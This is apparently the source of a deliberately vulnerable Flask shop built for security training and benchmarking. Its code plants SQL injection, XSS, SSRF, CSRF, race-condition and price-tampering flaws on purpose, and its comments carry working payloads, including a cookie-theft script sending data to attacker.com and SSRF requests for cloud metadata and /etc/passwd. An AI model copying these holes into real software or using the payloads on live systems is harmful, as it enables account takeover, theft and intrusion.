#!/usr/bin/env python3
"""
VulnShop - Deliberately Vulnerable Web Application
For security research, benchmarking, and educational purposes ONLY.
DO NOT deploy in production or expose to untrusted networks.
"""

from flask import Flask, render_template, request, redirect, session, jsonify
import sqlite3
import requests
import time
import os
from markupsafe import Markup

app = Flask(__name__)
app.secret_key = 'dev-secret-key-do-not-use-in-prod'

DATABASE = os.environ.get('DATABASE', 'vulnshop.db')


# ─────────────────────────── DATABASE ───────────────────────────

def get_db():
    conn = sqlite3.connect(DATABASE)
    conn.row_factory = sqlite3.Row
    return conn


def init_db():
    db = get_db()
    db.executescript('''
        CREATE TABLE IF NOT EXISTS users (
            id       INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT UNIQUE NOT NULL,
            password TEXT NOT NULL,
            email    TEXT DEFAULT '',
            balance  REAL DEFAULT 1000.0,
            is_admin INTEGER DEFAULT 0
        );

        CREATE TABLE IF NOT EXISTS products (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            name        TEXT NOT NULL,
            description TEXT,
            price       REAL NOT NULL
        );

        CREATE TABLE IF NOT EXISTS reviews (
            id         INTEGER PRIMARY KEY AUTOINCREMENT,
            product_id INTEGER NOT NULL,
            user_id    INTEGER NOT NULL,
            username   TEXT NOT NULL,
            content    TEXT NOT NULL,
            created_at DATETIME DEFAULT CURRENT_TIMESTAMP
        );

        CREATE TABLE IF NOT EXISTS cart (
            id         INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id    INTEGER NOT NULL,
            product_id INTEGER NOT NULL,
            quantity   INTEGER NOT NULL
        );

        CREATE TABLE IF NOT EXISTS coupons (
            id       INTEGER PRIMARY KEY AUTOINCREMENT,
            code     TEXT UNIQUE NOT NULL,
            discount REAL NOT NULL,
            used_by  INTEGER DEFAULT NULL
        );

        CREATE TABLE IF NOT EXISTS transfers (
            id           INTEGER PRIMARY KEY AUTOINCREMENT,
            from_user_id INTEGER NOT NULL,
            to_user_id   INTEGER NOT NULL,
            amount       REAL NOT NULL,
            created_at   DATETIME DEFAULT CURRENT_TIMESTAMP
        );

        INSERT OR IGNORE INTO users (username, password, email, balance, is_admin)
            VALUES ('admin', 'admin123', 'admin@vulnshop.com', 9999.99, 1);
        INSERT OR IGNORE INTO users (username, password, email, balance, is_admin)
            VALUES ('alice', 'alice123', 'alice@example.com', 500.0, 0);
        INSERT OR IGNORE INTO users (username, password, email, balance, is_admin)
            VALUES ('bob', 'bob123', 'bob@example.com', 250.0, 0);

        INSERT OR IGNORE INTO products (id, name, description, price) VALUES
            (1, 'Laptop Pro',          'High-performance laptop for professionals', 999.99),
            (2, 'Wireless Mouse',      'Ergonomic wireless mouse with long battery life', 29.99),
            (3, 'USB-C Hub',           '7-in-1 USB-C hub with HDMI and card reader', 49.99),
            (4, 'Mechanical Keyboard', 'RGB mechanical keyboard with tactile switches', 79.99),
            (5, 'Monitor 4K',          '27-inch 4K IPS display with HDR support', 399.99);

        INSERT OR IGNORE INTO coupons (code, discount) VALUES
            ('SAVE50',      50.0),
            ('DISCOUNT20',  20.0),
            ('FREECASH100', 100.0);
    ''')
    db.commit()
    db.close()


# ─────────────────────────── AUTH ───────────────────────────

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'GET':
        return render_template('login.html')

    username = request.form.get('username', '')
    password = request.form.get('password', '')
    db = get_db()

    # ══════════════════════════════════════════════════════════════
    # [VULN-1] SQL INJECTION — Authentication Bypass
    # User input is concatenated directly into the SQL query.
    # Payload: username = ' OR '1'='1' --
    # ══════════════════════════════════════════════════════════════
    query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
    try:
        user = db.execute(query).fetchone()
    except Exception as e:
        db.close()
        return render_template('login.html', error=f'DB Error: {e}')
    db.close()

    if user:
        session['user_id']  = user['id']
        session['username'] = user['username']
        session['is_admin'] = user['is_admin']
        return redirect('/')

    return render_template('login.html', error='Invalid credentials')


@app.route('/register', methods=['GET', 'POST'])
def register():
    if request.method == 'GET':
        return render_template('register.html')

    username = request.form.get('username', '')
    password = request.form.get('password', '')
    email    = request.form.get('email', '')

    db = get_db()
    try:
        db.execute('INSERT INTO users (username, password, email) VALUES (?, ?, ?)',
                   (username, password, email))
        db.commit()
    except sqlite3.IntegrityError:
        db.close()
        return render_template('register.html', error='Username already exists')
    db.close()
    return redirect('/login')


@app.route('/logout')
def logout():
    session.clear()
    return redirect('/login')


# ─────────────────────────── MAIN ───────────────────────────

@app.route('/')
def index():
    if 'user_id' not in session:
        return redirect('/login')
    db   = get_db()
    user = db.execute('SELECT * FROM users WHERE id = ?', (session['user_id'],)).fetchone()
    db.close()
    return render_template('index.html', user=user)


@app.route('/products')
def products():
    if 'user_id' not in session:
        return redirect('/login')
    db       = get_db()
    products = db.execute('SELECT * FROM products').fetchall()
    db.close()
    return render_template('products.html', products=products)


# ══════════════════════════════════════════════════════════════
# [VULN-2] REFLECTED XSS — Search Endpoint
# The query parameter `q` is wrapped in Markup(), bypassing
# Jinja2 auto-escaping and rendering raw HTML in the page.
# Payload: /search?q=<script>alert(document.cookie)</script>
# ══════════════════════════════════════════════════════════════
@app.route('/search')
def search():
    if 'user_id' not in session:
        return redirect('/login')

    q        = request.args.get('q', '')
    db       = get_db()
    products = db.execute(
        'SELECT * FROM products WHERE name LIKE ? OR description LIKE ?',
        (f'%{q}%', f'%{q}%')
    ).fetchall()
    db.close()

    # Markup() marks the string as safe — XSS payload executes in browser
    return render_template('search.html', query=Markup(q), products=products)


@app.route('/products/<int:product_id>')
def product_detail(product_id):
    if 'user_id' not in session:
        return redirect('/login')

    db      = get_db()
    product = db.execute('SELECT * FROM products WHERE id = ?', (product_id,)).fetchone()
    reviews = db.execute('SELECT * FROM reviews WHERE product_id = ?', (product_id,)).fetchall()
    db.close()

    if not product:
        return 'Product not found', 404

    # Reviews rendered with | safe in template — see product.html
    return render_template('product.html', product=product, reviews=reviews)


# ══════════════════════════════════════════════════════════════
# [VULN-3] STORED XSS — Product Reviews
# Review content is stored without sanitization and rendered
# with | safe in product.html, executing any embedded JS.
# Payload: <script>fetch('https://attacker.com?c='+document.cookie)</script>
# ══════════════════════════════════════════════════════════════
@app.route('/products/<int:product_id>/review', methods=['POST'])
def add_review(product_id):
    if 'user_id' not in session:
        return redirect('/login')

    content = request.form.get('content', '')
    db = get_db()
    # Raw HTML stored — no sanitization
    db.execute(
        'INSERT INTO reviews (product_id, user_id, username, content) VALUES (?, ?, ?, ?)',
        (product_id, session['user_id'], session['username'], content)
    )
    db.commit()
    db.close()
    return redirect(f'/products/{product_id}')


# ─────────────────────────── CART & CHECKOUT ───────────────────────────

@app.route('/cart')
def cart():
    if 'user_id' not in session:
        return redirect('/login')

    db    = get_db()
    items = db.execute('''
        SELECT c.id, c.quantity, p.name, p.price, p.id AS product_id,
               (c.quantity * p.price) AS subtotal
        FROM cart c JOIN products p ON c.product_id = p.id
        WHERE c.user_id = ?
    ''', (session['user_id'],)).fetchall()
    total = sum(item['subtotal'] for item in items)
    db.close()
    return render_template('cart.html', items=items, total=total)


# ══════════════════════════════════════════════════════════════
# [VULN-9] BUSINESS LOGIC #1 — Negative Quantity Cart
# No validation on quantity: a negative value (e.g. -99) yields
# a negative subtotal, crediting the attacker's balance on checkout.
# Payload: product_id=1 & quantity=-99
# ══════════════════════════════════════════════════════════════
@app.route('/cart/add', methods=['POST'])
def add_to_cart():
    if 'user_id' not in session:
        return redirect('/login')

    product_id = int(request.form.get('product_id'))
    quantity   = int(request.form.get('quantity', 1))
    # No min/max validation on quantity

    db       = get_db()
    existing = db.execute(
        'SELECT * FROM cart WHERE user_id = ? AND product_id = ?',
        (session['user_id'], product_id)
    ).fetchone()

    if existing:
        db.execute(
            'UPDATE cart SET quantity = quantity + ? WHERE user_id = ? AND product_id = ?',
            (quantity, session['user_id'], product_id)
        )
    else:
        db.execute(
            'INSERT INTO cart (user_id, product_id, quantity) VALUES (?, ?, ?)',
            (session['user_id'], product_id, quantity)
        )
    db.commit()
    db.close()
    return redirect('/cart')


@app.route('/cart/remove', methods=['POST'])
def remove_from_cart():
    if 'user_id' not in session:
        return redirect('/login')

    cart_id = request.form.get('cart_id')
    db = get_db()
    db.execute('DELETE FROM cart WHERE id = ? AND user_id = ?', (cart_id, session['user_id']))
    db.commit()
    db.close()
    return redirect('/cart')


# ══════════════════════════════════════════════════════════════
# [VULN-10] BUSINESS LOGIC #2 — Client-Side Price Tampering
# The order total is read from a hidden form field that the
# client controls. Sending total=0.01 pays almost nothing.
# The server never re-calculates the total from DB prices.
# Payload: intercept POST /checkout and set total=0.01
# ══════════════════════════════════════════════════════════════
@app.route('/checkout', methods=['GET', 'POST'])
def checkout():
    if 'user_id' not in session:
        return redirect('/login')

    db = get_db()

    if request.method == 'GET':
        items = db.execute('''
            SELECT c.id, c.quantity, p.name, p.price, p.id AS product_id,
                   (c.quantity * p.price) AS subtotal
            FROM cart c JOIN products p ON c.product_id = p.id
            WHERE c.user_id = ?
        ''', (session['user_id'],)).fetchall()
        real_total = sum(item['subtotal'] for item in items)
        db.close()
        return render_template('checkout.html', items=items, real_total=real_total)

    # Total comes from the form (client-controlled) — VULNERABLE
    total = float(request.form.get('total', 0))

    user = db.execute('SELECT * FROM users WHERE id = ?', (session['user_id'],)).fetchone()

    if user['balance'] < total:
        db.close()
        return render_template('checkout.html', error='Insufficient balance', items=[], real_total=0)

    db.execute('UPDATE users SET balance = balance - ? WHERE id = ?', (total, session['user_id']))
    db.execute('DELETE FROM cart WHERE user_id = ?', (session['user_id'],))
    db.commit()
    db.close()

    return render_template('checkout.html', success=True, total=total, items=[], real_total=0)


# ─────────────────────────── TRANSFER ───────────────────────────

# ══════════════════════════════════════════════════════════════
# [VULN-8] CSRF #2 — Fund Transfer Without Token
# The transfer form has no CSRF token. An attacker can embed
# a cross-origin form on any page and trigger transfers when
# a logged-in victim visits.
# Attack: <form action="http://target/transfer" method="POST">
#           <input name="to_user" value="attacker">
#           <input name="amount" value="9999">
#         </form><script>document.forms[0].submit()</script>
# ══════════════════════════════════════════════════════════════
@app.route('/transfer', methods=['GET', 'POST'])
def transfer():
    if 'user_id' not in session:
        return redirect('/login')

    db = get_db()

    if request.method == 'GET':
        user  = db.execute('SELECT * FROM users WHERE id = ?', (session['user_id'],)).fetchone()
        users = db.execute('SELECT id, username FROM users WHERE id != ?',
                           (session['user_id'],)).fetchall()
        history = db.execute('''
            SELECT t.*, u.username AS to_username
            FROM transfers t JOIN users u ON t.to_user_id = u.id
            WHERE t.from_user_id = ?
            ORDER BY t.created_at DESC LIMIT 10
        ''', (session['user_id'],)).fetchall()
        db.close()
        return render_template('transfer.html', user=user, users=users, history=history)

    to_username = request.form.get('to_user', '')
    try:
        amount = float(request.form.get('amount', 0))
    except ValueError:
        db.close()
        return render_template('transfer.html', error='Invalid amount')

    if amount <= 0:
        db.close()
        return render_template('transfer.html', error='Amount must be positive')

    sender    = db.execute('SELECT * FROM users WHERE id = ?', (session['user_id'],)).fetchone()
    recipient = db.execute('SELECT * FROM users WHERE username = ?', (to_username,)).fetchone()

    if not recipient:
        db.close()
        return render_template('transfer.html', error='User not found')

    if sender['balance'] < amount:
        db.close()
        return render_template('transfer.html', error='Insufficient funds')

    db.execute('UPDATE users SET balance = balance - ? WHERE id = ?', (amount, session['user_id']))
    db.execute('UPDATE users SET balance = balance + ? WHERE id = ?', (amount, recipient['id']))
    db.execute('INSERT INTO transfers (from_user_id, to_user_id, amount) VALUES (?, ?, ?)',
               (session['user_id'], recipient['id'], amount))
    db.commit()
    db.close()

    return render_template('transfer.html',
                           success=True, amount=amount, to_user=to_username,
                           user=sender, users=[], history=[])


# ══════════════════════════════════════════════════════════════
# [VULN-6] RACE CONDITION — Coupon Redemption (TOCTOU)
# The check (coupon unused?) and the update (mark as used) are
# two separate operations with an artificial delay between them.
# Two concurrent requests both pass the check before either
# commits the update, allowing the coupon to be used twice.
# Exploit: send 10+ parallel requests before any commits:
#   for i in $(seq 10); do
#     curl -s -b cookies.txt -X POST /apply_coupon -d 'code=SAVE50' &
#   done; wait
# ══════════════════════════════════════════════════════════════
@app.route('/apply_coupon', methods=['POST'])
def apply_coupon():
    if 'user_id' not in session:
        return jsonify({'error': 'Not authenticated'}), 401

    code = request.form.get('code', '')
    db   = get_db()

    coupon = db.execute('SELECT * FROM coupons WHERE code = ?', (code,)).fetchone()

    if not coupon:
        db.close()
        return jsonify({'error': 'Coupon not found'}), 404

    # CHECK: is coupon available?
    if coupon['used_by'] is not None:
        db.close()
        return jsonify({'error': 'Coupon already used'}), 400

    # Simulated processing delay — makes the race window large and easy to hit
    time.sleep(0.3)

    # UPDATE: mark used and credit balance (non-atomic with the check above)
    db.execute('UPDATE coupons SET used_by = ? WHERE code = ?',
               (session['user_id'], code))
    db.execute('UPDATE users SET balance = balance + ? WHERE id = ?',
               (coupon['discount'], session['user_id']))
    db.commit()
    db.close()

    return jsonify({'success': True,
                    'message': f'Coupon applied! +${coupon["discount"]:.2f} added to your balance'})


# ─────────────────────────── PROFILE ───────────────────────────

# ══════════════════════════════════════════════════════════════
# [VULN-7] CSRF #1 — Profile Update Without Token
# Changing email and password requires only a POST with the
# right field names — no CSRF token, no re-authentication.
# Attack: trick the victim into visiting a page with:
#   <form action="http://target/profile" method="POST">
#     <input name="email" value="attacker@evil.com">
#     <input name="password" value="hacked">
#   </form><script>document.forms[0].submit()</script>
# ══════════════════════════════════════════════════════════════
@app.route('/profile', methods=['GET', 'POST'])
def profile():
    if 'user_id' not in session:
        return redirect('/login')

    db = get_db()

    if request.method == 'POST':
        # No CSRF token validated
        new_email    = request.form.get('email', '')
        new_password = request.form.get('password', '')
        db.execute('UPDATE users SET email = ?, password = ? WHERE id = ?',
                   (new_email, new_password, session['user_id']))
        db.commit()
        user = db.execute('SELECT * FROM users WHERE id = ?', (session['user_id'],)).fetchone()
        db.close()
        return render_template('profile.html', user=user, success='Profile updated successfully')

    user = db.execute('SELECT * FROM users WHERE id = ?', (session['user_id'],)).fetchone()
    db.close()
    return render_template('profile.html', user=user)


# ─────────────────────────── SSRF ───────────────────────────

# ══════════════════════════════════════════════════════════════
# [VULN-4] SSRF #1 — URL Preview / Import
# The `url` parameter is passed directly to requests.get()
# with no validation on scheme, host, or IP range.
# Allows reading internal services, cloud metadata endpoints, etc.
# Payloads:
#   /url_preview?url=http://169.254.169.254/latest/meta-data/
#   /url_preview?url=http://localhost:5000/admin
#   /url_preview?url=file:///etc/passwd
# ══════════════════════════════════════════════════════════════
@app.route('/url_preview')
def url_preview():
    if 'user_id' not in session:
        return redirect('/login')

    url         = request.args.get('url', '')
    content     = ''
    status_code = None
    error       = None

    if url:
        try:
            resp        = requests.get(url, timeout=5, allow_redirects=True)
            content     = resp.text[:3000]
            status_code = resp.status_code
        except Exception as e:
            error = str(e)

    return render_template('url_preview.html',
                           url=url, content=content,
                           status_code=status_code, error=error)


# ══════════════════════════════════════════════════════════════
# [VULN-5] SSRF #2 — Webhook Notification
# The webhook_url form field is passed directly to requests.post()
# with no allowlist or host validation.
# Attacker can exfiltrate internal data or probe the network.
# Payloads:
#   webhook_url=http://169.254.169.254/latest/meta-data/
#   webhook_url=http://internal-service.local/api/secret
# ══════════════════════════════════════════════════════════════
@app.route('/webhook', methods=['GET', 'POST'])
def webhook():
    if 'user_id' not in session:
        return redirect('/login')

    if request.method == 'GET':
        return render_template('webhook.html')

    webhook_url = request.form.get('webhook_url', '')
    event_type  = request.form.get('event_type', 'test')

    payload = {
        'event':     event_type,
        'user':      session.get('username'),
        'timestamp': time.time()
    }

    try:
        resp = requests.post(webhook_url, json=payload, timeout=5)
        return render_template('webhook.html',
                               success=True,
                               response_code=resp.status_code,
                               response_body=resp.text[:500])
    except Exception as e:
        return render_template('webhook.html', error=str(e))


# ─────────────────────────── ADMIN ───────────────────────────

@app.route('/admin')
def admin():
    if 'user_id' not in session or not session.get('is_admin'):
        return 'Access denied', 403
    db    = get_db()
    users = db.execute('SELECT * FROM users').fetchall()
    db.close()
    return render_template('admin.html', users=users)


# ─────────────────────────── ENTRYPOINT ───────────────────────────

if __name__ == '__main__':
    if not os.path.exists(DATABASE):
        init_db()
    else:
        init_db()  # idempotent — INSERT OR IGNORE
    app.run(debug=True, host='0.0.0.0', port=5000, threaded=True)
